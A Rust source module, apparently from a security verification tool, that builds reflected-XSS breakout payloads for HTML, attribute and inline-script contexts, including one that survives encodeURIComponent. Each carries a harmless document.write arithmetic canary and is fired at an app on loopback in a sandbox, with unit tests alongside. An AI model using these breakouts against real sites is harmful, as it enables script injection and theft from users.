//! The payloads a server-reflected XSS is driven with, and the request targets they ride in. Pure —
//! the sandbox ([`super::sandbox`]) runs the app, navigates a headless browser to each target, and
//! reports whether the injected script executed. Each canary, when it runs, performs a runtime
//! arithmetic computation whose *result* (not the literal payload) is written into the page, so the
//! value only appears in the rendered DOM if the reflected input broke out of its context and the
//! browser executed it — a reflection that is escaped never computes the result.

use super::plan::{Entry, ReflectedXss};

/// One reflected-XSS attempt: the request target to navigate to and how to recognize a hit.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ReflectedAttempt {
    /// The path-and-query (or path) to request, relative to the app origin. The payload is already
    /// placed and percent-encoded; the sandbox prepends the loopback origin.
    pub request_target: String,
    /// The submitted body, for a payload carried in a body field; `None` for a URL-placed one.
    pub body: Option<ReflectedBody>,
    /// The raw payload value (before percent-encoding), kept for the human-readable reproduction.
    pub payload: String,
    /// A short label for the injection context this breakout targets (`js-single-quote`,
    /// `html-script`, …), reported in the reproduction.
    pub context: &'static str,
    /// The decimal string the canary computes and writes into the page *only if it executes*. A
    /// product of two factors, so it never appears literally in the payload (`a*b`), the page source,
    /// or a merely-escaped reflection; finding it in the rendered DOM proves the script ran.
    pub exec_token: String,
}

/// A body that carries the payload, and how it is encoded.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ReflectedBody {
    pub content_type: &'static str,
    pub text: String,
}

/// The encodings a body-field payload is submitted in: a form first, since any site can submit one
/// to the app, then JSON, which an attacker's page can send only where the app allows it.
const BODY_ENCODINGS: [&str; 2] = ["application/x-www-form-urlencoded", "application/json"];

/// One injection-context breakout: a label and a function from the canary call string to the payload
/// that places it in that context.
type Breakout = (&'static str, fn(&str) -> String);

/// The injection-context breakouts tried for a reflected XSS. Covers the common reflected-XSS
/// contexts: the value written into HTML element content, into a tag attribute, and interpolated into
/// a server-rendered inline `<script>` string. A breakout that does not match the real context is
/// neutralized by the server (escaped or re-encoded) and simply never executes.
const BREAKOUTS: &[Breakout] = &[
    ("html-script", |call| format!("<script>{call}</script>")),
    ("html-img", |call| format!("<img src=x onerror={call}>")),
    ("html-attr-double", |call| {
        format!("\"><script>{call}</script>")
    }),
    ("html-attr-single", |call| {
        format!("'><script>{call}</script>")
    }),
    ("html-attr-img", |call| {
        format!("\"><img src=x onerror={call}>")
    }),
    ("html-svg", |call| format!("<svg onload={call}>")),
    // Interpolated into a server-rendered inline script string. `encodeURIComponent` (a common,
    // insufficient defense here) leaves `' - . ( ) *` untouched, so a string-concatenation breakout
    // that computes with only those characters still executes.
    ("js-single-quote", |call| format!("'-{call}-'")),
    ("js-double-quote", |call| format!("\"-{call}-\"")),
    ("js-statement-single", |call| format!("';{call};//")),
    ("js-statement-double", |call| format!("\";{call};//")),
    ("js-template", |call| format!("${{{call}}}")),
];

/// The reflected-XSS attempts for a probe: each context breakout, carrying a canary that writes a
/// per-attempt computed token so one attempt's hit never confirms another's. `seed` (the probe
/// nonce) makes the tokens unique across findings in one run.
pub fn reflected_xss_attempts(probe: &ReflectedXss, seed: u32) -> Vec<ReflectedAttempt> {
    let encodings: &[Option<&'static str>] = match &probe.entry {
        Entry::Body(Some(_)) => &[Some(BODY_ENCODINGS[0]), Some(BODY_ENCODINGS[1])],
        _ => &[None],
    };
    let mut out = Vec::new();
    for (variant, encoding) in encodings.iter().enumerate() {
        for (index, (context, wrap)) in BREAKOUTS.iter().enumerate() {
            let (a, b) = factors(seed, (variant * BREAKOUTS.len() + index) as u32);
            let product = u64::from(a) * u64::from(b);
            // `document.write(a*b)` renders the product into the page when the script runs. The
            // source reflection holds the literal `a*b`; only execution yields the product.
            let call = format!("document.write({a}*{b})");
            let payload = wrap(&call);
            let (request_target, body) = match encoding {
                Some(content_type) => (
                    fill_slots(&probe.path, None),
                    place_body(&probe.entry, &payload, content_type),
                ),
                None => (place_payload(&probe.entry, &probe.path, &payload), None),
            };
            out.push(ReflectedAttempt {
                request_target,
                body,
                payload,
                context,
                exec_token: product.to_string(),
            });
        }
    }
    out
}

/// The body carrying `value` in the probe's body field, in `content_type`.
fn place_body(entry: &Entry, value: &str, content_type: &'static str) -> Option<ReflectedBody> {
    let Entry::Body(Some(name)) = entry else {
        return None;
    };
    let text = if content_type == "application/json" {
        serde_json::json!({ name.as_str(): value }).to_string()
    } else {
        format!("{}={}", percent_encode(name), percent_encode(value))
    };
    Some(ReflectedBody { content_type, text })
}

/// The legitimate request carrying a plain `value` where the payload would ride: its target, and
/// the form body for a body-field input.
pub fn benign_request(probe: &ReflectedXss, value: &str) -> (String, Option<ReflectedBody>) {
    match &probe.entry {
        Entry::Body(Some(_)) => (
            fill_slots(&probe.path, None),
            place_body(&probe.entry, value, BODY_ENCODINGS[0]),
        ),
        _ => (place_payload(&probe.entry, &probe.path, value), None),
    }
}

/// Two distinct ~5-digit factors derived from the seed and attempt index, so every attempt computes a
/// different product and the product is never a substring of the `a*b` the payload carries.
fn factors(seed: u32, index: u32) -> (u32, u32) {
    let mix = |salt: u32| {
        let h = seed
            .wrapping_mul(2_654_435_761)
            .wrapping_add(index.wrapping_mul(40_503))
            .wrapping_add(salt.wrapping_mul(2_246_822_519));
        10_007 + (h % 80_000)
    };
    let a = mix(1);
    let mut b = mix(7);
    if b == a {
        b = a + 2;
    }
    (a, b)
}

/// The request target carrying a plain `value` where the payload would ride: the legitimate
/// request a fix must keep answering, and keep showing `value` in, when it showed it before.
pub fn benign_target(probe: &ReflectedXss, value: &str) -> String {
    place_payload(&probe.entry, &probe.path, value)
}

/// Places the percent-encoded payload into the request target for the probe's entry: a query
/// parameter, a path segment, or an appended URL segment. Any other `{slot}` in the path is filled
/// with a neutral `1` so the route still matches.
fn place_payload(entry: &Entry, path: &str, payload: &str) -> String {
    let encoded = percent_encode(payload);
    match entry {
        Entry::Query(name) => {
            let filled = fill_slots(path, None);
            format!("{filled}?{name}={encoded}")
        }
        Entry::PathParam(name) => fill_slots(path, Some((name, &encoded))),
        // The whole path is the input (a catch-all route): append the payload as a final segment.
        Entry::Url => format!("{}/{encoded}", fill_slots(path, None).trim_end_matches('/')),
        // The planner only yields the URL-placed entries above; fall back to a query so nothing panics.
        _ => format!("{}?x={encoded}", fill_slots(path, None)),
    }
}

/// Fills `{slot}` segments: the named payload slot with `value`, every other slot with a neutral `1`.
fn fill_slots(path: &str, payload_slot: Option<(&str, &str)>) -> String {
    path.split('/')
        .map(|segment| {
            if let Some(name) = segment.strip_prefix('{').and_then(|s| s.strip_suffix('}')) {
                match payload_slot {
                    Some((slot, value)) if slot == name => value.to_owned(),
                    _ => "1".to_owned(),
                }
            } else {
                segment.to_owned()
            }
        })
        .collect::<Vec<_>>()
        .join("/")
}

/// Percent-encodes a value for a URL query or path position: everything outside the unreserved set is
/// escaped, so the server receives exactly the payload after its own decode.
fn percent_encode(text: &str) -> String {
    let mut out = String::with_capacity(text.len() * 3);
    for byte in text.bytes() {
        match byte {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
                out.push(byte as char);
            }
            other => out.push_str(&format!("%{other:02X}")),
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::verify::plan::Method;

    fn probe(entry: Entry, path: &str) -> ReflectedXss {
        ReflectedXss {
            method: Method::Get,
            path: path.to_owned(),
            entry,
            auth: None,
        }
    }

    #[test]
    fn a_body_field_is_submitted_as_a_form_and_as_json() {
        let mut posted = probe(
            Entry::Body(Some("comment".to_owned())),
            "/posts/{id}/preview",
        );
        posted.method = Method::Post;
        let attempts = reflected_xss_attempts(&posted, 3);
        assert_eq!(attempts.len(), BREAKOUTS.len() * 2);
        assert!(
            attempts
                .iter()
                .all(|a| a.request_target == "/posts/1/preview")
        );
        let form = attempts.first().and_then(|a| a.body.as_ref()).unwrap();
        assert_eq!(form.content_type, "application/x-www-form-urlencoded");
        assert!(
            form.text
                .starts_with("comment=%3Cscript%3Edocument.write%28"),
            "{}",
            form.text
        );
        let json = attempts.last().and_then(|a| a.body.as_ref()).unwrap();
        assert_eq!(json.content_type, "application/json");
        let value: serde_json::Value = serde_json::from_str(&json.text).unwrap();
        assert!(
            value["comment"]
                .as_str()
                .unwrap()
                .contains("document.write(")
        );
        // Every attempt computes its own token, across both encodings.
        let mut tokens: Vec<&str> = attempts.iter().map(|a| a.exec_token.as_str()).collect();
        tokens.sort_unstable();
        tokens.dedup();
        assert_eq!(tokens.len(), attempts.len());
        let (target, body) = benign_request(&posted, "plain1");
        assert_eq!(target, "/posts/1/preview");
        assert_eq!(body.map(|b| b.text).as_deref(), Some("comment=plain1"));
    }

    #[test]
    fn a_query_probe_places_an_encoded_payload_in_the_named_parameter() {
        let attempts =
            reflected_xss_attempts(&probe(Entry::Query("t".to_owned()), "/unsubscribe"), 1);
        assert_eq!(attempts.len(), BREAKOUTS.len());
        assert!(
            attempts
                .iter()
                .all(|a| a.request_target.starts_with("/unsubscribe?t="))
        );
        // The single-quote breakout — the one that survives `encodeURIComponent` — is present and its
        // payload is a string-concatenation break-out carrying the write canary.
        let js = attempts
            .iter()
            .find(|a| a.context == "js-single-quote")
            .unwrap();
        assert!(js.payload.starts_with("'-document.write(") && js.payload.ends_with(")-'"));
        // The percent-encoded single quote precedes the canary in the request target.
        assert!(js.request_target.contains("%27-document.write"));
    }

    #[test]
    fn the_exec_token_is_the_product_not_the_literal_factors() {
        let attempts = reflected_xss_attempts(&probe(Entry::Query("q".to_owned()), "/s"), 42);
        for attempt in &attempts {
            // The payload carries `a*b`; the token is their product and never appears literally in it.
            assert!(attempt.payload.contains('*'));
            assert!(!attempt.payload.contains(&attempt.exec_token));
            assert!(attempt.exec_token.chars().all(|c| c.is_ascii_digit()));
        }
        // Tokens are distinct across the attempts, so one breakout's hit cannot confirm another's.
        let mut tokens: Vec<&str> = attempts.iter().map(|a| a.exec_token.as_str()).collect();
        tokens.sort_unstable();
        tokens.dedup();
        assert_eq!(tokens.len(), attempts.len());
    }

    #[test]
    fn a_path_param_probe_fills_the_slot_and_neutralizes_others() {
        let attempts = reflected_xss_attempts(
            &probe(Entry::PathParam("name".to_owned()), "/u/{id}/{name}"),
            3,
        );
        let first = &attempts[0];
        assert!(first.request_target.starts_with("/u/1/"));
        assert!(!first.request_target.contains("{name}"));
        assert!(!first.request_target.contains("{id}"));
    }

    #[test]
    fn the_benign_target_carries_the_plain_value_in_the_payload_slot() {
        let query = probe(Entry::Query("q".to_owned()), "/search");
        assert_eq!(benign_target(&query, "plain1"), "/search?q=plain1");
        let slot = probe(Entry::PathParam("name".to_owned()), "/hello/{name}/{id}");
        assert_eq!(benign_target(&slot, "plain1"), "/hello/plain1/1");
    }

    #[test]
    fn distinct_seeds_yield_distinct_tokens() {
        let a = reflected_xss_attempts(&probe(Entry::Query("t".to_owned()), "/p"), 1);
        let b = reflected_xss_attempts(&probe(Entry::Query("t".to_owned()), "/p"), 2);
        assert_ne!(a[0].exec_token, b[0].exec_token);
    }
}
